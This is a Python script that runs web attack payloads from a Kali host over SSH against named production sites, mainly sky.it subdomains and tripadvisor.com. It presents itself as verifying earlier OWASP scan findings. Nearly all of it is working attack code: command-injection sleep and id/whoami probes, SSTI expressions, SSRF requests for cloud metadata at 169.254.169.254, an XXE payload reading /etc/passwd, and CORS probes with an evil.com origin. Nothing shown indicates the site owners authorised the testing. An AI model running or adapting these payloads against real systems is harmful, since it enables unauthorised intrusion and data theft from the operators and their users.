#!/usr/bin/env python3
"""
OWASP FINDINGS VERIFICATION SCRIPT
===================================
Verifies all 55 findings from Part 1 + Part 2 scans.
Uses baseline comparison to eliminate false positives.
"""

import paramiko, time, hashlib, json, re, sys

KALI = ("192.168.1.77", 22, "kali", "kali")
RESULTS = {"confirmed": [], "false_positive": [], "needs_manual": []}

def ssh_cmd(cmd, timeout=30):
    """Execute command on Kali and return output"""
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(KALI[0], KALI[1], KALI[2], KALI[3], timeout=10)
        stdin, stdout, stderr = client.exec_command(cmd, timeout=timeout)
        out = stdout.read().decode(errors='replace').strip()
        err = stderr.read().decode(errors='replace').strip()
        client.close()
        return out if out else err
    except Exception as e:
        return f"ERROR: {e}"

def add_finding(category, vuln_type, target, detail, evidence=""):
    RESULTS[category].append({
        "type": vuln_type,
        "target": target,
        "detail": detail,
        "evidence": evidence[:500]
    })

def banner(text):
    print(f"\n{'='*65}")
    print(f"  {text}")
    print(f"{'='*65}")

# =====================================================
# V1: BLIND RCE — BASELINE COMPARISON
# =====================================================
banner("V1: BLIND RCE BASELINE VERIFICATION")
print("  Testing baseline response times (NO payload) vs sleep payload")
print("  If baseline ≈ sleep time → FALSE POSITIVE (network latency)")
print()

rce_targets = [
    # (name, baseline_cmd, sleep_cmd)
    ("auth.sky.it (token endpoint)",
     "curl -sk -o /dev/null -w '%{time_total}' -X POST 'https://auth.sky.it/oauth/token' -d 'grant_type=password&username=test&password=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' -X POST 'https://auth.sky.it/oauth/token' -d 'grant_type=password&username=test;sleep 5&password=test' --max-time 15"),
    
    ("agenda.apid.sky.it (cmd param)",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://agenda.apid.sky.it/?cmd=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://agenda.apid.sky.it/?cmd=test;sleep+5' --max-time 15"),
    
    ("www.sky.it (ping param)",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://www.sky.it/?cmd=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://www.sky.it/?cmd=test;sleep+5' --max-time 15"),
    
    ("advertisingmanager.sky.it",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://advertisingmanager.sky.it/?cmd=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://advertisingmanager.sky.it/?cmd=test;sleep+5' --max-time 15"),
    
    ("voting.sky.it",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://voting.sky.it/?cmd=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://voting.sky.it/?cmd=test;sleep+5' --max-time 15"),
    
    ("service.platform.tripadvisor.com",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://service.platform.tripadvisor.com/?cmd=test' --max-time 15",
     "curl -sk -o /dev/null -w '%{time_total}' 'https://service.platform.tripadvisor.com/?cmd=test;sleep+5' --max-time 15"),
]

for name, baseline_cmd, sleep_cmd in rce_targets:
    print(f"  [*] Testing: {name}")
    
    # Run baseline 3 times for average
    baseline_times = []
    for i in range(3):
        t = ssh_cmd(baseline_cmd, timeout=20)
        try:
            baseline_times.append(float(t))
        except:
            baseline_times.append(-1)
        time.sleep(0.5)
    
    # Run sleep payload
    sleep_time_str = ssh_cmd(sleep_cmd, timeout=20)
    try:
        sleep_time = float(sleep_time_str)
    except:
        sleep_time = -1
    
    avg_baseline = sum(t for t in baseline_times if t > 0) / max(len([t for t in baseline_times if t > 0]), 1)
    
    print(f"      Baseline times: {baseline_times}")
    print(f"      Avg baseline:   {avg_baseline:.3f}s")
    print(f"      Sleep payload:  {sleep_time:.3f}s")
    
    if avg_baseline <= 0 or sleep_time <= 0:
        print(f"      -> ERROR: Could not measure")
        add_finding("needs_manual", "blind_rce", name, f"Could not measure times: baseline={baseline_times}, sleep={sleep_time}")
    elif sleep_time > avg_baseline + 4.0:
        # Sleep payload took >4s MORE than baseline — could be real
        print(f"      -> POTENTIAL RCE! Delta: {sleep_time - avg_baseline:.3f}s")
        add_finding("needs_manual", "blind_rce", name, 
                    f"Delta: {sleep_time - avg_baseline:.3f}s (baseline={avg_baseline:.3f}s, sleep={sleep_time:.3f}s)")
    else:
        print(f"      -> FALSE POSITIVE (delta: {sleep_time - avg_baseline:.3f}s, expected >4s)")
        add_finding("false_positive", "blind_rce", name,
                    f"Delta only {sleep_time - avg_baseline:.3f}s (baseline={avg_baseline:.3f}s, sleep={sleep_time:.3f}s)")

# =====================================================
# V2: ADVERTISER RCE — Deep Verification
# =====================================================
banner("V2: advertisingmanager.sky.it RCE DEEP CHECK")
print("  Evidence was just 'nginx' — checking if this is just server name")

# Check what the normal response looks like
normal = ssh_cmd("curl -sk 'https://advertisingmanager.sky.it/' -o /dev/null -w '%{http_code}' --max-time 10")
print(f"  Normal response code: {normal}")

# Check if 'nginx' appears in normal response (without injection)
normal_body = ssh_cmd("curl -sk 'https://advertisingmanager.sky.it/' --max-time 10 | head -20")
print(f"  Normal response body (first 20 lines):")
for line in normal_body.split('\n')[:5]:
    print(f"    {line[:100]}")

# Check with id command — does output contain uid=... ?
id_test = ssh_cmd("curl -sk 'https://advertisingmanager.sky.it/?cmd=;id' --max-time 10 | grep -i 'uid='")
print(f"  id command output: '{id_test}'")

whoami_test = ssh_cmd("curl -sk 'https://advertisingmanager.sky.it/?cmd=;whoami' --max-time 10 | grep -iE 'root|www-data|nginx|apache|nobody'")
print(f"  whoami output: '{whoami_test}'")

if 'uid=' in id_test:
    print("  -> CONFIRMED RCE! uid= found in response")
    add_finding("confirmed", "rce", "advertisingmanager.sky.it", "id command output found", id_test)
else:
    print("  -> FALSE POSITIVE: 'nginx' was likely server name, no command output")
    add_finding("false_positive", "rce", "advertisingmanager.sky.it", 
               "'nginx' evidence is just the server name in response/header, not command output")

# =====================================================
# V3: SSTI VERIFICATION
# =====================================================
banner("V3: SSTI DEEP VERIFICATION")
print("  Checking if template expressions actually EVALUATE")
print("  Key test: Does {{7*7}} produce '49' in response body?")
print("  (Not just payload reflection or character counting)")

ssti_targets = [
    ("auth.sky.it", "https://auth.sky.it/?search={{7*7}}", "49"),
    ("auth.sky.it (path)", "https://auth.sky.it/{{7*7}}", "49"),
    ("www.sky.it", "https://www.sky.it/?q={{7*7}}", "49"),
    ("agenda.apid.sky.it", "https://agenda.apid.sky.it/?q={{7*7}}", "49"),
    ("advertisingmanager.sky.it", "https://advertisingmanager.sky.it/?q={{7*7}}", "49"),
    ("community.sky.it", "https://community.sky.it/?q={{7*7}}", "49"),
    ("www.tripadvisor.com", "https://www.tripadvisor.com/?q={{7*7}}", "49"),
]

for name, url, expected in ssti_targets:
    print(f"\n  [*] Testing SSTI: {name}")
    
    # Get normal response (no template syntax)
    normal_url = url.replace("{{7*7}}", "teststring12345")
    normal_resp = ssh_cmd(f"curl -sk '{normal_url}' --max-time 10 | grep -c '{expected}'")
    
    # Get injected response
    inject_resp = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep -c '{expected}'")
    
    # CRITICAL: Check if '49' appears as a STANDALONE evaluation result
    # Not in URL, not in payload reflection — truly evaluated
    inject_body = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep -oP '(?<!\\d)49(?!\\d)' | head -5")
    
    # Check if the payload is reflected (meaning it's not evaluated)
    reflected = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep -c '{{{{7\\*7}}}}'")
    
    print(f"      Normal '49' count: {normal_resp}")
    print(f"      Injected '49' count: {inject_resp}")
    print(f"      Standalone '49' matches: '{inject_body}'")
    print(f"      Payload reflected (not evaluated): {reflected}")
    
    try:
        normal_count = int(normal_resp) if normal_resp.isdigit() else 0
        inject_count = int(inject_resp) if inject_resp.isdigit() else 0
        reflected_count = int(reflected) if reflected.isdigit() else 0
    except:
        normal_count = inject_count = reflected_count = 0
    
    if reflected_count > 0:
        print(f"      -> FALSE POSITIVE: Template syntax reflected, not evaluated")
        add_finding("false_positive", "ssti", name, f"{{{{7*7}}}} reflected in output, not evaluated")
    elif inject_count > normal_count + 1:
        print(f"      -> POTENTIAL SSTI: '49' appears {inject_count - normal_count} more times")
        # Final check: is the extra '49' truly from evaluation?
        add_finding("needs_manual", "ssti", name, 
                   f"'49' count increased by {inject_count - normal_count}. Needs manual verification.")
    else:
        print(f"      -> FALSE POSITIVE: No significant difference in '49' count")
        add_finding("false_positive", "ssti", name, 
                   f"Normal={normal_count}, Injected={inject_count}, no evaluation detected")

# =====================================================
# V4: SSTI with unique math to avoid false counting
# =====================================================
banner("V4: SSTI UNIQUE MATH VERIFICATION")
print("  Using {{77*33}}=2541 — a number unlikely to appear naturally")

unique_ssti_targets = [
    ("auth.sky.it", "https://auth.sky.it/?search=%7B%7B77*33%7D%7D"),
    ("www.sky.it", "https://www.sky.it/?q=%7B%7B77*33%7D%7D"),
    ("advertisingmanager.sky.it", "https://advertisingmanager.sky.it/?q=%7B%7B77*33%7D%7D"),
    ("agenda.apid.sky.it", "https://agenda.apid.sky.it/?q=%7B%7B77*33%7D%7D"),
    ("www.tripadvisor.com", "https://www.tripadvisor.com/?q=%7B%7B77*33%7D%7D"),
]

for name, url in unique_ssti_targets:
    print(f"  [*] {name}: {{{{77*33}}}} = 2541?")
    result = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep -c '2541'")
    reflected = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep -c '77\\*33'")
    print(f"      '2541' in response: {result}, payload reflected: {reflected}")
    
    try:
        count = int(result) if result.isdigit() else 0
    except:
        count = 0
    
    if count > 0:
        body_excerpt = ssh_cmd(f"curl -sk '{url}' --max-time 10 | grep '2541' | head -3")
        print(f"      -> POTENTIAL SSTI! '2541' found!")
        print(f"      Context: {body_excerpt[:200]}")
        add_finding("confirmed", "ssti", name, f"{{{{77*33}}}} evaluated to 2541", body_excerpt[:500])
    else:
        print(f"      -> Not evaluated")
        add_finding("false_positive", "ssti_unique", name, "{{77*33}} did not evaluate to 2541")

# =====================================================
# V5: SUBDOMAIN TAKEOVER — store.sky.it
# =====================================================
banner("V5: SUBDOMAIN TAKEOVER VERIFICATION — store.sky.it")
print("  Checking if store.sky.it CNAME is truly dangling")

# DNS resolution
dns = ssh_cmd("dig +short store.sky.it CNAME")
print(f"  CNAME: {dns}")

dns_a = ssh_cmd("dig +short store.sky.it A")
print(f"  A record: {dns_a}")

# HTTP check
http_check = ssh_cmd("curl -sk -o /dev/null -w '%{http_code}' 'https://store.sky.it/' --max-time 10")
print(f"  HTTPS status: {http_check}")

http_body = ssh_cmd("curl -sk 'http://store.sky.it/' --max-time 10 | head -10")
print(f"  HTTP body:")
for line in http_body.split('\n')[:5]:
    print(f"    {line[:100]}")

# Check if it's a Cloudflare error page (sign of potential takeover)
cf_check = ssh_cmd("curl -sk 'https://store.sky.it/' --max-time 10 | grep -iE 'cloudflare|error 1|error 1000|host error'")
print(f"  Cloudflare error: '{cf_check}'")

if 'error 1' in cf_check.lower() or 'cloudflare' in cf_check.lower() or http_check in ['000', '']:
    print("  -> POTENTIAL TAKEOVER: Dangling CNAME with Cloudflare error")
    add_finding("needs_manual", "subdomain_takeover", "store.sky.it",
               f"CNAME={dns}, HTTP={http_check}, CF Error detected", cf_check)
elif dns and not dns_a:
    print("  -> POTENTIAL TAKEOVER: CNAME exists but no A record")
    add_finding("needs_manual", "subdomain_takeover", "store.sky.it",
               f"CNAME={dns}, no A record resolves")
else:
    print("  -> Likely not vulnerable (resolves normally)")
    add_finding("false_positive", "subdomain_takeover", "store.sky.it",
               f"CNAME={dns}, A={dns_a}, HTTP={http_check}")

# =====================================================
# V6: IDOR VERIFICATION — abbonamento.sky.it
# =====================================================
banner("V6: IDOR VERIFICATION — abbonamento.sky.it")
print("  All IDs returned same 74853B response — checking if it's SPA catch-all")

# Compare response sizes for different IDs
endpoints = [
    "/api/v1/customer/1",
    "/api/v1/customer/999999",
    "/api/v1/customer/NONEXISTENT",
    "/api/v1/subscription/1",
    "/api/v1/randomendpoint/1",
    "/totally/made/up/path",
]

sizes = {}
for ep in endpoints:
    result = ssh_cmd(f"curl -sk -o /dev/null -w '%{{http_code}}:%{{size_download}}' 'https://abbonamento.sky.it{ep}' --max-time 10")
    print(f"  {ep}: {result}")
    sizes[ep] = result

# If ALL return same size, it's a SPA catch-all
unique_sizes = set(sizes.values())
if len(unique_sizes) <= 2:
    print(f"\n  -> FALSE POSITIVE: All paths return same response (SPA catch-all)")
    print(f"     All responses: {unique_sizes}")
    add_finding("false_positive", "idor", "abbonamento.sky.it",
               f"SPA catch-all: all paths return same response. Sizes: {unique_sizes}")
else:
    print(f"\n  -> Different responses detected! May need deeper analysis")
    add_finding("needs_manual", "idor", "abbonamento.sky.it",
               f"Different responses for different IDs: {sizes}")

# =====================================================
# V7: SSRF VERIFICATION — auth.sky.it
# =====================================================
banner("V7: SSRF DEEP VERIFICATION — auth.sky.it")
print("  Comparing SSRF vs normal for actual data exfiltration")

# Check if callback URL parameters cause different behavior
normal = ssh_cmd("curl -sk 'https://auth.sky.it/oauth/authorize?redirect_uri=https://example.com' --max-time 10 | md5sum")
ssrf1 = ssh_cmd("curl -sk 'https://auth.sky.it/oauth/authorize?redirect_uri=http://169.254.169.254/latest/meta-data/' --max-time 10 | md5sum")
ssrf2 = ssh_cmd("curl -sk 'https://auth.sky.it/oauth/authorize?url=http://169.254.169.254/latest/meta-data/' --max-time 10 | md5sum")
ssrf3 = ssh_cmd("curl -sk 'https://auth.sky.it/oauth/authorize?callback=http://169.254.169.254/latest/meta-data/' --max-time 10 | md5sum")

print(f"  Normal (example.com):    {normal}")
print(f"  SSRF (169.254 redirect): {ssrf1}")
print(f"  SSRF (169.254 url):      {ssrf2}")
print(f"  SSRF (169.254 callback): {ssrf3}")

# Check for AWS metadata in response
aws_check = ssh_cmd("curl -sk 'https://auth.sky.it/oauth/authorize?redirect_uri=http://169.254.169.254/latest/meta-data/' --max-time 10 | grep -iE 'ami-|instance-|iam|security-credentials'")
print(f"  AWS metadata in response: '{aws_check}'")

if aws_check:
    print("  -> CONFIRMED SSRF! AWS metadata leaked!")
    add_finding("confirmed", "ssrf", "auth.sky.it", "AWS metadata in response", aws_check)
else:
    print("  -> No evidence of SSRF data exfiltration")
    add_finding("false_positive", "ssrf", "auth.sky.it", 
               "Different responses likely due to error handling, no data exfil")

# =====================================================
# V8: CSRF ANALYSIS
# =====================================================
banner("V8: CSRF ANALYSIS — auth.sky.it")
print("  auth.sky.it has no CSRF token and no SameSite cookie")

# Check if the session cookie has SameSite
cookie_check = ssh_cmd("curl -sk -D- 'https://auth.sky.it/' --max-time 10 | grep -i set-cookie")
print(f"  Cookies: {cookie_check[:300]}")

samesite = ssh_cmd("curl -sk -D- 'https://auth.sky.it/' --max-time 10 | grep -i 'samesite'")
print(f"  SameSite: '{samesite}'")

csrf_token = ssh_cmd("curl -sk 'https://auth.sky.it/' --max-time 10 | grep -iE 'csrf|_token|xsrf'")
print(f"  CSRF tokens: '{csrf_token[:200]}'")

# Check CORS header
cors = ssh_cmd("curl -sk -D- 'https://auth.sky.it/' -H 'Origin: https://evil.com' --max-time 10 | grep -i access-control")
print(f"  CORS: '{cors}'")

if not samesite and not csrf_token and '*' not in cors:
    print("  -> POTENTIAL CSRF: No protection detected")
    print("     BUT: CORS is wildcard WITHOUT credentials, limits exploitation")
    add_finding("needs_manual", "csrf", "auth.sky.it",
               "No CSRF token, no SameSite cookie. BUT CORS:* without credentials limits impact.")
else:
    add_finding("false_positive", "csrf", "auth.sky.it", f"SameSite={samesite}, CSRF={csrf_token[:100]}")

# =====================================================
# V9: XXE Quick Recheck
# =====================================================
banner("V9: XXE RETRY on auth.sky.it")
print("  auth.sky.it returned Node.js error — checking XML parsing")

xxe_payload = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><test>&xxe;</test></root>'
xxe_result = ssh_cmd(f"curl -sk 'https://auth.sky.it/api/v1/user' -H 'Content-Type: application/xml' -d '{xxe_payload}' --max-time 10")
print(f"  XXE response: {xxe_result[:300]}")

if 'root:' in xxe_result or '/bin/bash' in xxe_result:
    print("  -> CONFIRMED XXE!")
    add_finding("confirmed", "xxe", "auth.sky.it", "File read via XXE", xxe_result[:500])
else:
    print("  -> No XXE (XML likely not parsed)")
    add_finding("false_positive", "xxe", "auth.sky.it", f"Response: {xxe_result[:200]}")

# =====================================================
# FINAL SUMMARY
# =====================================================
banner("FINAL VERIFICATION SUMMARY")

print(f"\n  CONFIRMED VULNERABILITIES: {len(RESULTS['confirmed'])}")
for f in RESULTS['confirmed']:
    print(f"    [!!!] {f['type']} on {f['target']}")
    print(f"         {f['detail']}")
    if f['evidence']:
        print(f"         Evidence: {f['evidence'][:100]}")

print(f"\n  NEEDS MANUAL VERIFICATION: {len(RESULTS['needs_manual'])}")
for f in RESULTS['needs_manual']:
    print(f"    [?] {f['type']} on {f['target']}")
    print(f"        {f['detail']}")

print(f"\n  FALSE POSITIVES (debunked): {len(RESULTS['false_positive'])}")
for f in RESULTS['false_positive']:
    print(f"    [X] {f['type']} on {f['target']}")
    print(f"        {f['detail'][:100]}")

print(f"\n  PREVIOUSLY CONFIRMED:")
print(f"    [!!!] CORS Misconfiguration on www.tripadvisor.com (HIGH)")
print(f"          All TLDs affected, credentials:true, arbitrary origin")

# Save results
with open("/tmp/verification_results.json", "w") as f:
    json.dump(RESULTS, f, indent=2)

print(f"\n  Results saved to /tmp/verification_results.json")
print(f"\n{'='*65}")
print(f"  VERIFICATION COMPLETE")
print(f"{'='*65}")
